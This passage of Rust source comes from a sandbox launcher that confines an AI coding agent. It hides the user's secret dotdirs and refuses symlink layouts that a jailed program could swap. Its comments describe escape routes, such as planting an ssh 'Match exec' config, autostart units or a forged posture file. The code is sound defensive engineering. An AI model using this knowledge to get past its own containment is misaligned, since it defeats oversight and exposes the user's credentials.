    /// point there, and nothing can be made there from the jail.
    pub read_only: Vec<PathBuf>,
    /// The person's own places: the home, and the host folder behind each
    /// folder the jail shows read-write, but the worktree's (the project's
    /// `.git` names it, and the agent writes that file). On Linux a link a
    /// program in the jail can change covers a place only in them.
    pub own: Vec<PathBuf>,
    /// The host folders behind the person's read-only paths (the home's
    /// dotfiles, a profile's `extra_ro`): own too, for a place that is there.
    pub own_read_only: Vec<PathBuf>,
    /// The host folders the jail writes, as named and as they lead
    /// ([`HiddenPlace::steered_by`]).
    pub writable: Vec<PathBuf>,
    /// What the guard needs as it is, as named and as it leads: its binary,
    /// the agent's command, the agent's settings that carry the hook, the
    /// folder of the system profiles. No place a link leads into one, or
    /// that holds one, is hidden.
    pub guard: Vec<PathBuf>,
    /// What the jail works in or runs on: the project (as named and as it
    /// leads) and the system's own folders. No place a link leads to that
    /// holds one is hidden (one inside the project is: the project's own
    /// secrets are there).
    pub work: Vec<PathBuf>,
    /// The profile's read-only paths, as named and as they lead: what the
    /// jail works in too ([`PlaceFacts::work`]), but never over a dotdir the
    /// jail never shows ([`PlaceFacts::hiding_first`]).
    pub read_only_work: Vec<PathBuf>,
    /// The project: a dotdir a link leads into it is hidden there, and
    /// that is said.
    pub project: Vec<PathBuf>,
    /// The jail is macOS's sandbox: each place is denied where it leads
    /// ([`LinkedPlan::denies`]), never covered by a mount.
    pub macos: bool,
}

impl PlaceFacts {
    /// No link may move a mask or a deny onto `place`: it overlaps what the
    /// guard needs, either way, or it holds what the jail works in or runs
    /// on.
    fn needs(&self, place: &Path) -> bool {
        self.guard.iter().any(|need| paths_overlap(need, place))
            || self
                .work
                .iter()
                .chain(&self.read_only_work)
                .any(|need| need.starts_with(place))
    }

    /// These facts for the places the jail never shows (a hidden dotdir,
    /// InnerWarden's own folder): a profile's read-only path never keeps
    /// one from being hidden where a link leads it. Hiding wins, the place
    /// is hidden there ([`LinkedPlan::hidden`]), and a read-only path in it
    /// is left out ([`extra_ro_refusal`]). Before, a read-only path at or
    /// inside the place `~/.aws` leads to made the jail leave that place as
    /// it was, and the whole of it was readable.
    pub fn hiding_first(&self) -> PlaceFacts {
        PlaceFacts {
            read_only_work: Vec::new(),
            ..self.clone()
        }
    }

    /// Linux: `place` is in one of the person's own places.
    fn own_place(&self, place: &Path, there: bool) -> bool {
        self.own.iter().any(|own| place.starts_with(own))
            || (there && self.own_read_only.iter().any(|own| place.starts_with(own)))
    }

    /// Whether a place that a link a program in the jail can change leads
    /// to is left as it is: on Linux one outside the person's own places,
    /// where a mount would land on what the jail runs on; on macOS one in
    /// or above a place of the system ([`MACOS_SYSTEM_PLACES`]), but never
    /// one in the project, which the jail works in (a project kept under
    /// `/private/tmp` or `/Applications`).
    fn leaves_steered(&self, place: &Path, there: bool) -> bool {
        if self.macos {
            !self.in_project(place)
                && MACOS_SYSTEM_PLACES
                    .iter()
                    .any(|system| paths_overlap(Path::new(system), place))
        } else {
            !self.own_place(place, there)
        }
    }

    /// What is said of such a place: on macOS always (the sandbox lets the
    /// jail read everywhere else); on Linux only where the jail shows it,
    /// for elsewhere it is not in the jail at all.
    fn said_steered(&self, nominal: &Path, place: &Path) -> Option<String> {
        (self.macos || !jail_views(place, &self.shown).is_empty())
            .then(|| left_steered(nominal, place))
    }

    /// `place` is in the project.
    fn in_project(&self, place: &Path) -> bool {
        self.project.iter().any(|folder| place.starts_with(folder))
    }
}

/// PURE. The folders a jail shows read-only, as the jail sees them: the
/// home's dotfiles ([`DOTFILE_RO`]) and the profile's read-only paths.
pub fn read_only_shown(input: &ContainArgs, home: &Path) -> Vec<PathBuf> {
    DOTFILE_RO
        .iter()
        .map(|name| home.join(name))
        .chain(input.extra_ro.iter().cloned())
        .collect()
}

/// PURE. What the planner of the places a jail hides knows of a jail
/// ([`PlaceFacts`]), from the arguments and the host facts: `existing` the
/// home's dotdirs and dotfiles that are there, `agent_command` where the
/// agent's command is on the host, `tmpdir` the launcher's temporary
/// folder, and `real` where a host path leads.
#[allow(clippy::too_many_arguments)]
pub fn place_facts(
    input: &ContainArgs,
    home: &Path,
    worktree: Option<&Worktree>,
    existing: &[PathBuf],
    iw_binary: &Path,
    agent_command: Option<&Path>,
    tmpdir: &Path,
    macos: bool,
    real: impl Fn(&Path) -> PathBuf,
) -> PlaceFacts {
    let mut shown = shown_host_folders(input, home, worktree, existing, &real);
    let mut read_only = read_only_shown(input, home);
    let worktree_folders: Vec<PathBuf> = worktree
        .map(|worktree| vec![worktree.git_dir.clone(), worktree.common_dir.clone()])
        .unwrap_or_default();
    let own: Vec<PathBuf> = std::iter::once(home.to_path_buf())
        .chain(
            shown
                .iter()
                .filter(|(jail, _)| !read_only.contains(jail) && !worktree_folders.contains(jail))
                .map(|(_, host)| host.clone()),
        )
        .collect();
    let own_read_only: Vec<PathBuf> = shown
        .iter()
        .filter(|(jail, _)| read_only.contains(jail))
        .map(|(_, host)| host.clone())
        .collect();
    let mut writable: Vec<PathBuf> = shown
        .iter()
        .filter(|(jail, _)| !read_only.contains(jail))
        .flat_map(|(jail, host)| [jail.clone(), host.clone()])
        .chain(input.extra_rw.iter().cloned())
        .collect();
    if macos {
        writable.extend(MACOS_WRITABLE.iter().map(PathBuf::from));
        writable.push(tmpdir.to_path_buf());
        writable.push(home.join("Library/Caches"));
    } else {
        for system in LINUX_SYSTEM_SHOWN {
            shown.push((PathBuf::from(system), PathBuf::from(system)));
            read_only.push(PathBuf::from(system));
        }
    }
    let named_and_led = |paths: Vec<PathBuf>| {
        let mut out = paths.clone();
        for path in paths {
            let led = real(&path);
            if !out.contains(&led) {
                out.push(led);
            }
        }
        out
    };
    let mut guard = vec![iw_binary.to_path_buf()];
    guard.extend(agent_command.map(Path::to_path_buf));
    guard.extend(AGENT_SETTINGS.iter().map(|name| home.join(name)));
    guard.extend(
        Path::new(innerwarden_agent_guard::profiles::SYSTEM_PROFILES_PATH)
            .parent()
            .map(Path::to_path_buf),
    );
    let mut work = named_and_led(vec![input.project.clone()]);
    work.extend(SYSTEM_FOLDERS.iter().map(PathBuf::from));
    PlaceFacts {
        home: home.to_path_buf(),
        shown,
        read_only,
        own,
        own_read_only,
        writable,
        guard: named_and_led(guard),
        work,
        read_only_work: named_and_led(input.extra_ro.clone()),
        project: vec![input.project.clone()],
        macos,
    }
}

/// PURE. The link through which a program in the jail can change where a
/// place leads: the first link on the way (`links`, each as found on the
/// host) that sits in a folder the jail writes (`writable`). `own_entry`
/// is the place's own entry where the jail hides it as named (a dotdir,
/// InnerWarden's folder), which the jail cannot change; every other link
/// counts.
pub fn steering_link<'a>(
    links: &'a [PathBuf],
    own_entry: Option<&Path>,
    writable: &[PathBuf],
) -> Option<&'a PathBuf> {
    links
        .iter()
        .filter(|link| Some(link.as_path()) != own_entry)
        .find(|link| {
            link.parent()
                .is_some_and(|folder| writable.iter().any(|w| folder.starts_with(w)))
        })
}

/// A place the host reaches by name (a dotdir the jail never shows, a link
/// inside one, InnerWarden's own folder on macOS) through a link that sits
/// in a folder the jail writes refuses the launch, as InnerWarden's
/// folder kept as a link does on Linux ([`iw_folder_link_refused`]): no
/// mount or deny pins a link, so a program in the jail could replace it on
/// the host with a folder of its own, and the host's `ssh`, `gpg`, `aws` or
/// guard would read what it put there (an `ssh` config's `Match exec`, a
/// `credential_process`). The remedy is to take that link off the way.
pub fn steered_link_refused(nominal: &Path, link: &Path) -> ContainError {
    ContainError::Unsupported(format!(
        "{} goes through {}, a link in a folder a program in the jail can write: that program \
         could replace the link on the host, and the host would then find its files at {}. \
         Replace the link with what it leads to, or link {} straight to its place, and start \
         the jail again",
        printable(nominal),
        printable(link),
        printable(nominal),
        printable(nominal)
    ))
}

/// The launcher's records folder reached through a link in a folder the
/// jail writes (`~/.local/state` a link) refuses an identified Linux jail:
/// a program in it could replace that link with a folder of its own, and
/// the launcher and the dashboard would then read the records it put
/// there. A mount pins a folder, never a link, so this protection cannot be
/// built at that place, and the words say so. The only remedy is the
/// folder itself in place of the link: a link to the records folder would
/// sit in the same folder the jail writes.
pub fn records_link_refused(records: &Path, link: &Path) -> ContainError {
    ContainError::Unsupported(format!(
        "the launcher keeps its records of identified jails in {}, and the way there goes \
         through {}, a link in a folder a program in the jail can write: that program could \
         replace the link with a folder of its own, and the launcher and the dashboard would \
         then read records it made. A link cannot be held in place the way a folder can, so \
         the identified jail does not start. Replace {} with the folder it leads to, and \
         start the jail again",
        printable(records),
        printable(link),
        printable(link)
    ))
}

/// A profile's hidden home path reached through a link in a folder the
/// jail writes (`~/.cache/git` a link, for `.cache/git/credential`)
/// refuses a Linux jail: the jail covers where the path leads, and a mount
/// pins a folder, never a link, so a program in the jail could replace the
/// link with a folder of its own. The host's programs would then read what
/// it put there, and write there what the path was hidden for (a
/// credential cache's socket, a token), at the path's own name. The only
/// remedy is the folder itself in place of the link: a link to it would sit
/// in the same folder the jail writes.
pub fn hidden_home_link_refused(nominal: &Path, link: &Path) -> ContainError {
    ContainError::Unsupported(format!(
        "the hidden home path '{}' goes through {}, a link in a folder a program in the jail \
         can write: that program could replace the link with a folder of its own, and the \
         programs on the host would then read and write that folder at '{}'. A link cannot \
         be held in place the way a folder can, so the jail does not start. Replace {} with \
         the folder it leads to, and start the jail again",
        printable(nominal),
        printable(link),
        printable(nominal),
        printable(link)
    ))
}

/// Said of a hidden place that a link a program in the jail can change
/// leads outside the person's own places.
fn left_steered(nominal: &Path, leads_to: &Path) -> String {
    format!(
        "{} leads outside your home, to {}, through a link a program in the jail can change: \
         the jail does not hide that place; to hide it, keep it in your home",
        printable(nominal),
        printable(leads_to)
    )
}

/// Said of a hidden place that leads onto what the jail needs.
fn left_needed(nominal: &Path, leads_to: &Path) -> String {
    format!(
        "{} leads to {}, where the jail keeps what it needs (the project, the guard, \
         the agent's settings, a read-only path or the system): the jail does not hide it \
         there; to hide it, keep it apart from those",
        printable(nominal),
        printable(leads_to)
    )
}

/// Said of a dotdir the jail never shows whose links the launcher looked
/// for only so far ([`INNER_WALK_ENTRIES`], [`INNER_WALK_DEPTH`]).
pub fn left_unwalked(dotdir: &Path) -> String {
    format!(
        "{} holds more than {INNER_WALK_ENTRIES} entries, folders more than \
         {INNER_WALK_DEPTH} deep, or a folder the launcher cannot read: the jail looked \
         for links in it only so far, and one past them that leads where the jail shows \
         is not hidden there",
        printable(dotdir)
    )
}

/// The most entries the launcher looks at inside one dotdir the jail never
/// shows, for the links in it.
pub const INNER_WALK_ENTRIES: usize = 100_000;

/// The deepest folder the launcher looks in inside one such dotdir.
pub const INNER_WALK_DEPTH: usize = 32;

/// A link inside a dotdir the jail never shows ([`HiddenPlace::inner`])
/// that leads to nothing yet, where a Linux jail shows that place
/// read-write: a program in the jail could make it, and the host's `ssh`
/// or `gpg` would read it through the link. What it should be, a file or a
/// folder, is the person's to say, so the launch is refused.
pub fn inner_link_to_nothing_refused(nominal: &Path, leads_to: &Path) -> ContainError {
    ContainError::Unsupported(format!(
        "{} is a link to {}, which is not there, in a folder a program in the jail can write: \
         that program could make it, and the host would read it as {}. Make it (an empty file \
         or folder), or remove the link, and start the jail again",
        printable(nominal),
        printable(leads_to),
        printable(nominal)
    ))
}

/// Said of a hidden place whose links loop.
fn left_loop(nominal: &Path) -> String {
    format!(
        "{} is a link that loops: the jail hides nothing through it; to hide it, fix the link",
        printable(nominal)
    )
}

/// Said of a dotdir the jail never shows that a link leads into the project.
fn said_in_project(nominal: &Path, leads_to: &Path) -> String {
    format!(
        "{} leads into your project, to {}: the jail hides it there too (the agent \
         cannot read it, nor change what you keep there)",
        printable(nominal),
        printable(leads_to)
    )
}

/// A path as the launcher prints it: a character that would steer the
/// terminal (a control character such as a line break or an escape, or one
/// that reorders text) is printed as its escape, so a name a program in
/// the jail picks cannot erase or forge what is said.
pub(crate) fn printable(path: &Path) -> String {
    let mut out = String::new();
    for c in path.to_string_lossy().chars() {
        if c.is_control()
            || matches!(c, '\u{200e}' | '\u{200f}' | '\u{202a}'..='\u{202e}' | '\u{2066}'..='\u{2069}')
        {
            out.extend(c.escape_unicode());
        } else {
            out.push(c);
        }
    }
    out
}

/// PURE. The places a jail hides, `places`, at every other place a Linux
/// jail shows where each really is on the host, and where each leads for
/// the macOS sandbox (`facts.macos`).
///
/// A place the jail never shows can be a link into a folder it shows
/// (`~/.ssh` a link to `.config/ssh`, `~/.config` bound): the jail covers
/// `~/.ssh` as named, and showed the key through `~/.config/ssh`. Each
/// place is taken where it leads, every link on the way followed (any
/// number, `leads_to`), and covered at each place a folder the jail shows
/// holds it (`facts.shown`), at any depth, also where that folder is itself
/// a link to a folder above the place. Besides the place as named, and
/// those in `covered`, which are covered already. On macOS it is denied
/// where it leads, also outside the home.
///
/// A refusal only for a place the host reaches by name (`from_deny_read`
/// false: a dotdir, InnerWarden's folder) through a link a program in the
/// jail can change ([`HiddenPlace::steered_by`], [`steered_link_refused`]),
/// wherever that link leads, loops included: no mount or deny pins a link.
/// Otherwise a link a person keeps never stops the jail. A place that
/// leads onto what the jail needs ([`PlaceFacts::needs`]: the guard, the
/// agent's settings, the folder of the system profiles, in or above them;
/// the project, a read-only path or the system, above them) is left as it
/// is, and so is one whose links loop. Each is said (`LinkedPlan::left`).
/// A place not there yet is covered only where the jail shows it
/// read-write, and made first ([`LinkedPlan::missing`]). A dotdir hidden
/// inside the project (`from_deny_read` false) is said too. A `deny_read`
/// place a link the agent can change leads where a mask could land on what
/// the jail runs on was left before ([`plan_denied_paths`]).
///
/// A place with no link on the way and no folder shown above it gives
/// nothing: in every common layout the jail is the one it was.
pub fn plan_linked_places(
    places: &[HiddenPlace],
    facts: &PlaceFacts,
    covered: &[PathBuf],
    from_deny_read: bool,
) -> Result<LinkedPlan, ContainError> {
    let mut plan = LinkedPlan::default();
    for place in places {
        if let (false, Some(link)) = (from_deny_read, &place.steered_by) {
            return Err(steered_link_refused(&place.nominal, link));
        }
        let Some(leads_to) = &place.leads_to else {
            plan.left.push(left_loop(&place.nominal));
            continue;
        };
        let linked = *leads_to != place.nominal;
        if linked && facts.needs(leads_to) {
            plan.left.push(left_needed(&place.nominal, leads_to));
            continue;
        }
        if linked && !from_deny_read {
            plan.hidden.push((place.nominal.clone(), leads_to.clone()));
        }
        if facts.macos {
            if linked {
                if !plan.denies.contains(leads_to) {
                    plan.denies.push(leads_to.clone());
                }
                if !from_deny_read && facts.in_project(leads_to) {
                    plan.left.push(said_in_project(&place.nominal, leads_to));
                }
            }
            continue;
        }
        let mut needs = false;
        let mut views: Vec<PathBuf> = Vec::new();
        for (jail, host) in &facts.shown {
            let Ok(rest) = leads_to.strip_prefix(host) else {
                continue;
            };
            let view = jail.join(rest);
            if view == place.nominal
                || covered.contains(&view)
                || views.contains(&view)
                || plan.masks.iter().any(|mask| mask.abs == view)
                || (!place.there && facts.read_only.contains(jail))
            {
                continue;
            }
            if linked && facts.needs(&view) {
                needs = true;
                continue;
            }
            views.push(view);
        }
        if needs {
            plan.left.push(left_needed(&place.nominal, leads_to));
        }
        if place.inner && !place.there && !views.is_empty() {
            return Err(inner_link_to_nothing_refused(&place.nominal, leads_to));
        }
        if linked && !from_deny_read && views.iter().any(|view| facts.in_project(view)) {
            plan.left.push(said_in_project(&place.nominal, leads_to));
        }
        if !place.there && !views.is_empty() {
            plan.missing.push((leads_to.clone(), views.clone()));
        }
        plan.masks.extend(views.into_iter().map(|abs| DenyPath {
            abs,
            is_dir: place.is_dir || !place.there,
        }));
    }
    Ok(plan)
}

/// PURE. The project paths `deny_read` names (`found`), as the jail hides
/// them: each where it leads (`DenyPath::abs`, as before: a mask on Linux,
/// a deny on macOS), and at every other place a Linux jail shows it
/// ([`plan_linked_places`]). One that a link leads onto what the jail needs
/// is left as it is and said, and so is one that a link a program in the
/// jail can change (every link in the project) leads where a mask or a
/// deny could land on what the jail runs on: on Linux outside the person's
/// own places, on macOS a place of the system. A path the person names
/// outside the project (absolute, or with `..`) with no such link on the
/// way is hidden where it leads, as it always was. One with no link on the
/// way is masked where it is, as it always was. A path that is not there
/// is not masked.
pub fn plan_denied_paths(found: &[HiddenPlace], facts: &PlaceFacts) -> (Vec<DenyPath>, LinkedPlan) {
    let mut masks: Vec<DenyPath> = Vec::new();
    let mut kept: Vec<HiddenPlace> = Vec::new();
    let mut left: Vec<String> = Vec::new();
    for place in found.iter().filter(|place| place.there) {
        let Some(leads_to) = &place.leads_to else {
            continue;
        };
        if *leads_to != place.nominal {
            if facts.needs(leads_to) {
                left.push(left_needed(&place.nominal, leads_to));
                continue;
            }
            if place.steered_by.is_some() && facts.leaves_steered(leads_to, true) {
                left.extend(facts.said_steered(&place.nominal, leads_to));
                continue;
            }
        }
        if masks.iter().any(|mask| mask.abs == *leads_to) {
            continue;
        }
        masks.push(DenyPath {
            abs: leads_to.clone(),
            is_dir: place.is_dir,
        });
        kept.push(place.clone());
    }
    let covered: Vec<PathBuf> = masks.iter().map(|mask| mask.abs.clone()).collect();
    // `deny_read` places never refuse: the project is the agent's to write.
    let mut linked = plan_linked_places(&kept, facts, &covered, true).unwrap_or_default();
    left.append(&mut linked.left);
    linked.left = left;
    (masks, linked)
}

/// PURE. The home paths a jail never shows, each OS's own: on Linux the
/// dotdirs it never binds ([`DOTDIR_DENY`]); on macOS those its sandbox
/// denies ([`MACOS_DOTDIR_DENY`], [`MACOS_HOME_DENY`]).
pub fn never_shown_home_paths(home: &Path, macos: bool) -> Vec<PathBuf> {
    let names: Vec<&str> = if macos {
        MACOS_DOTDIR_DENY
            .iter()
            .chain(MACOS_HOME_DENY)
            .copied()
            .collect()
    } else {
        DOTDIR_DENY.to_vec()
    };
    names.into_iter().map(|name| home.join(name)).collect()
}

/// Linux: InnerWarden's own folder kept as a link (a dotfiles manager's
/// `~/.config/innerwarden`) refuses the launch. The link is an entry in
/// `~/.config`, which the jail binds read-write, and no mount can pin a
/// link in place: a program in the jail could replace it with a folder of
/// its own on the host, whose files the host's guard reads. The remedy is
/// to make it the folder it leads to.
pub fn iw_folder_link_refused(named: &Path, leads_to: &Path) -> ContainError {
    ContainError::Unsupported(format!(
        "{} is a link (to {}), and on Linux a program in the jail could replace that link \
         on the host: replace the link with the folder it leads to (remove the link, then \
         move {} to {}), and start the jail again",
        printable(named),
        printable(leads_to),
        printable(leads_to),
        printable(named)
    ))
}

/// Where the home folder a hidden path is in leads on the host, when the
/// jail binds that folder read-write ([`writable_home_dirs`]) and shows it
/// (`shown`, [`shown_host_folders`]): what is below that place is what the
/// jail shows below the folder.
fn writable_folder_target<'a>(
    nominal: &Path,
    home: &Path,
    shown: &'a [(PathBuf, PathBuf)],
) -> Option<&'a Path> {
    let first = nominal.strip_prefix(home).ok()?.components().next()?;
    let name = first.as_os_str().to_str()?;
    if !DOTDIR_RW.contains(&name) || DOTDIR_DENY.contains(&name) {
        return None;
    }
    let folder = home.join(name);
    shown
        .iter()
        .find(|(jail, _)| *jail == folder)
        .map(|(_, host)| host.as_path())
}

/// PURE. The host folders (and files) a jail shows under their own names,
/// each as `(where the jail shows it, where its host path resolves)`: the
/// home's dotdirs and dotfiles it binds that exist (`existing`), the
/// project, the worktree's folders and the read-only paths. `real`
/// resolves a host path's links.
pub fn shown_host_folders(
    input: &ContainArgs,
    home: &Path,
    worktree: Option<&Worktree>,
    existing: &[PathBuf],
    real: impl Fn(&Path) -> PathBuf,
) -> Vec<(PathBuf, PathBuf)> {
    let mut shown: Vec<(PathBuf, PathBuf)> = DOTDIR_RW
        .iter()
        .chain(DOTFILE_RO)
        .filter(|name| !DOTDIR_DENY.contains(name))
        .map(|name| home.join(name))
        .filter(|path| existing.contains(path))
        .map(|path| {
            let host = real(&path);
            (path, host)
        })
        .collect();
    let mut same = vec![input.project.clone()];
    if let Some(worktree) = worktree {
        same.push(worktree.git_dir.clone());
        same.push(worktree.common_dir.clone());
    }
    shown.extend(same.into_iter().map(|path| (path.clone(), path)));
    // Each read-only path where the jail lays it, from the host folder it
    // is laid from.
    shown.extend(
        input
            .extra_ro
            .iter()
            .map(|dest| (dest.clone(), extra_ro_source(input, dest).to_path_buf())),
    );
    shown
}

/// The home's folders a jail binds read-write, where a hidden path that is
/// not there yet is made (empty, 0700) before the jail starts, so what a
/// host program makes there later is under the mask too.
pub fn writable_home_dirs() -> &'static [&'static str] {
    DOTDIR_RW
}

/// Host facts the pure builders need, resolved by `contain_io` and injected so the
/// builders stay deterministic + testable.
#[derive(Debug, Clone)]
pub struct JailInputs {
    pub args: ContainArgs,
    pub home: PathBuf,
    pub tmpdir: PathBuf,
    pub iw_binary: PathBuf,
    pub agent_binary: Option<ResolvedBinary>,
    pub worktree: Option<Worktree>,
    pub usr_merged: bool,
    pub stdin_is_tty: bool,
    /// Absolute dotdir paths under `$HOME` that actually exist (binds are filtered
    /// to these so bwrap does not fail on a missing source).
    pub existing_paths: Vec<PathBuf>,
    /// The InnerWarden secret dir, SYMLINK-RESOLVED. On macOS `sandbox-exec` matches
    /// the real path, so a symlinked `~/.config` (dotfile managers) would evade a
    /// deny of the nominal path - the resolved path is denied as well.
    pub iw_config_real: PathBuf,
    /// Linux: every other place the jail shows that secret dir, through a
    /// home folder it binds that is a link ([`other_jail_views`]), each
    /// covered like the dir itself. Empty where the dir is shown only as
    /// named or as it resolves (every common layout), and on macOS, where
    /// the sandbox matches the resolved path.
    pub iw_config_shown: Vec<PathBuf>,
    /// The secret dir as named is itself a link (a dotfiles manager's
    /// `~/.config/innerwarden`): `iw_config_real` is where it leads. On
    /// Linux such a launch is refused ([`iw_folder_link_refused`]): the link
    /// is an entry in the `~/.config` the jail binds read-write, which no
    /// mount can pin, so a program in the jail could replace it on the
    /// host. On macOS the sandbox denies writing the folder as named, the
    /// link with it, and denies where it leads.
    pub iw_config_link: bool,
    /// The place that link leads to is left as it is ([`plan_linked_places`]:
    /// onto what the jail needs, round in a loop, or, through a link a
    /// program in the jail can change, onto what the jail runs on): it is
    /// neither covered nor denied there, and the launcher says so
    /// ([`JailInputs::left`]). A project or path that overlaps it is still
    /// refused.
    pub iw_config_left: bool,
    /// Linux: every other place the jail shows a place it hides that a link
    /// leads somewhere else, a dotdir it never shows or a `deny_read` path
    /// ([`plan_linked_places`]), each covered like the place itself, after
    /// every other mask. Empty in every common layout.
    pub linked_masks: Vec<DenyPath>,
    /// Linux: each of those places not there yet, with its masks, made by
    /// the real run before the jail starts ([`LinkedPlan::missing`]).
    #[cfg_attr(not(target_os = "linux"), allow(dead_code))]
    pub linked_missing: Vec<(PathBuf, Vec<PathBuf>)>,
    /// macOS: where each dotdir the sandbox denies leads, when a link leads
    /// it somewhere else, denied read and write like the dotdir itself.
    pub linked_denies: Vec<PathBuf>,
    /// Each dotdir the jail never shows that a link leads somewhere else,
    /// with the place it leads to, where the jail hides it there
    /// ([`LinkedPlan::hidden`]): a worktree, writable or read-only path that
    /// overlaps that place is refused, as one over the dotdir as named is.
    pub hidden_targets: Vec<(PathBuf, PathBuf)>,
    /// What the launcher says of each place it hides and leaves as it is
    /// (onto what the jail needs, round in a loop, or through a link a
    /// program in the jail can change), and of each dotdir it hides inside
    /// the project.
    pub left: Vec<String>,
    /// The project secrets to mask (glob-expanded + statted by the I/O layer).
    pub deny_paths: Vec<DenyPath>,
    /// The descriptor bwrap writes its start-up facts to (`--info-fd`). `None`
    /// unless the launch asked for an identity record.
    pub info_fd: Option<i32>,
    /// The descriptor bwrap reads the launch record from and mounts, read-only,
    /// at [`JAIL_RECORD_PATH`] (`--ro-bind-data`). `None` unless the launch
    /// asked for an identity record.
    ///
    /// [`JAIL_RECORD_PATH`]: innerwarden_agent_guard::identity::JAIL_RECORD_PATH
    pub record_fd: Option<i32>,
    /// The descriptor bwrap reads the key of Active Defence on this host from
    /// and mounts, read-only, at [`JAIL_SPKI_PIN_PATH`] (`--ro-bind-data`).
    /// The launcher read it from the host's file with the host's real owners;
    /// inside the jail's user namespace the owners cannot be told apart.
    /// `None` without a key the launcher believes, and unless the launch asked
    /// for an identity record.
    ///
    /// [`JAIL_SPKI_PIN_PATH`]: innerwarden_agent_guard::identity::JAIL_SPKI_PIN_PATH
    pub key_fd: Option<i32>,
    /// The descriptor bwrap reads the launcher's marker from and mounts,
    /// read-only, at [`SYSTEM_PROFILES_MARKER_PATH`] (`--ro-bind-data`): the
    /// launcher proved, with the host's real owners, that the way to the
    /// system profiles file is root's alone. Only for a jail with no launch
    /// record, and only when that file exists; `None` otherwise, so a host
    /// without the file runs the jail it always did.
    ///
    /// [`SYSTEM_PROFILES_MARKER_PATH`]: crate::agent_profiles::SYSTEM_PROFILES_MARKER_PATH
    pub profiles_marker_fd: Option<i32>,
    /// The descriptor bwrap reads the person's posture from and mounts,
    /// read-only, at the posture file of the jail's home
    /// ([`innerwarden_agent_guard::posture::POSTURE_FILE`], `--ro-bind-data`):
    /// the word the person chose (`default` or `strict`), read and checked by
    /// the launcher, or nothing where the person has none. The jail hides
    /// InnerWarden's folder, so without it the hook in the jail ran strict
    /// whatever the person chose. `None` binds an empty file there instead:
    /// the hook runs strict, and a program in the jail still cannot put a
    /// posture of its own in its place.
    pub posture_fd: Option<i32>,
    /// Linux: the ports the jail's programs may connect to over TCP
    /// ([`connect_ports`]), handed to its first program
    /// ([`crate::jail_scope::ENV_CONNECT_PORTS`]); `None` for every port.
    pub connect_ports: Option<Vec<u16>>,
    /// The launcher's own records directory, as named and as resolved, and
    /// on Linux at every other place the jail shows it
    /// ([`other_jail_views`]), hidden inside an identified jail: the agent
    /// works in a home that holds it. Empty unless the launch asked for an
    /// identity record.
    pub records_dirs: Vec<PathBuf>,
    /// Linux: the home folders the person's session runs from on its own
    /// ([`AUTOSTART_PLACES`]), each that is there, as named, as resolved
    /// and at every other place the jail shows it: read-only in the jail,
    /// so a program in it cannot leave a unit, a `.desktop` file or an
    /// environment that runs at the next login, outside the jail. The real
    /// run makes each one that is not there first ([`crate::contain_io`]).
    /// Empty on macOS, in a dry run where none is there, and in the tests'
    /// common inputs. All of [`run_as_person_places`]: one reached through
    /// a link in a folder the jail writes is laid where it leads
    /// ([`run_place_link_kept`]), and one the jail shows nowhere is left
    /// out (a program in the jail cannot write it).
    pub autostart_dirs: Vec<PathBuf>,
    /// Linux: each of those places that is not there, in a folder the jail
    /// writes: the real run makes it, empty, before the jail is planned
    /// again, and refuses the launch where it cannot
    /// ([`run_place_not_made`]).
    #[cfg_attr(not(target_os = "linux"), allow(dead_code))]
    pub autostart_missing: Vec<PathBuf>,
    /// Linux: each of [`AUTOSTART_FILES`] there, laid like
    /// [`JailInputs::autostart_dirs`]: read-only, a bind holds the file in
    /// place.
    pub autostart_files: Vec<PathBuf>,
    /// Linux: each of those files not there, in a folder the jail writes:
    /// the real run makes it, empty, first.
    #[cfg_attr(not(target_os = "linux"), allow(dead_code))]
    pub autostart_missing_files: Vec<PathBuf>,
    /// Linux: the home's folders of programs in the person's `PATH`
    /// ([`user_bin_places`]), laid like [`JailInputs::autostart_dirs`]:
    /// read-only. Empty with [`ContainArgs::writable_user_bin`].
    pub user_bin_dirs: Vec<PathBuf>,
    /// Variables the launcher keeps out of the programs it runs to start the
    /// jail, handed to the jail's command as they were ([`launch_env`]).
    /// Empty unless the launch asked for an identity record.
    pub child_env: Vec<(String, String)>,
    /// The jail was started under the identified filter, so its programs
    /// cannot make user namespaces of their own: the fact the launch record
    /// carries (`jail.userns_closed`). Decided by the launcher before the jail
    /// is built ([`launch::filter_plan`]); `false` unless the launch asked
    /// for an identity record. It puts nothing in the argv: the filter is
    /// [`JailInputs::seccomp_fd`]. Read by the Linux launcher only.
    #[cfg_attr(not(target_os = "linux"), allow(dead_code))]
    pub close_userns: bool,
    /// The descriptor bwrap reads the jail's seccomp filter from
    /// (`--seccomp`, [`innerwarden_agent_guard::seccomp`]): the terminal
    /// filter for a plain jail, the identified one with `--identity` (or the
    /// terminal one where the host takes only that). `None` where the
    /// launcher's start-up probe found this host cannot start a jail with
    /// either, and the jail then runs as it did before the filter.
    pub seccomp_fd: Option<i32>,
    /// The home paths a jail profile hides, each as the jail sees it and
    /// whether it is a folder ([`HiddenPlan::masks`]): covered by an empty
    /// mount after every writable bind (Linux). Empty without such a
    /// profile.
    pub hide_paths: Vec<DenyPath>,
    /// The same paths as the sandbox denies them, as named and as they
    /// resolve ([`HiddenPlan::denies`], macOS). Empty without such a
    /// profile.
    pub hide_denies: Vec<PathBuf>,
    /// Every link on the way to those paths ([`HiddenPlan::links`]): the
    /// macOS sandbox keeps each that sits in a folder the jail may write in
    /// place as itself ([`macos_pins`]). Read by macOS only; empty without
    /// such a profile.
    pub hide_links: Vec<PathBuf>,
    /// What of the host's resolver `/etc/resolv.conf` leads to where it is a
    /// link into `/run` ([`launch::resolv_conf_target`]): the file, or a
    /// folder of resolver data alone ([`launch::resolv_conf_bind`]), bound
    /// read-only at that same place over the jail's empty `/run`, so the
    /// host's name resolution works in the jail and nothing else of the
    /// host's `/run` is shown. `None` where `/etc/resolv.conf` is a file of
    /// its own, or names nothing there.
    pub resolv_conf: Option<PathBuf>,
    /// The instance whose record the jail must hold before its command
    /// starts ([`launch::gated_child`]): set by the launcher only under a
    /// profile that starts the jail once the host admitted it. `None`
    /// otherwise, and the command is the jail's child as it always was.
    pub gate_instance: Option<String>,
    /// The host's `~/.claude` as named, where it leads, and every other
    /// place a folder the jail shows writable shows it: each covered with an
    /// empty folder (Linux) or denied writing (macOS). The jail's own
    /// `~/.claude` is bound over the first ([`ProjectClaude`]).
    pub claude_views: Vec<PathBuf>,
    /// Linux: each file under `~/.claude` a hook in the person's Claude
    /// Code settings runs, shown read-only from the host in the jail's own
    /// `~/.claude`. Found by the real run ([`crate::contain_io`]).
    pub claude_hook_files: Vec<PathBuf>,
    /// Each of the project's [`PROJECT_GUARD_NAMES`] that is there (and no
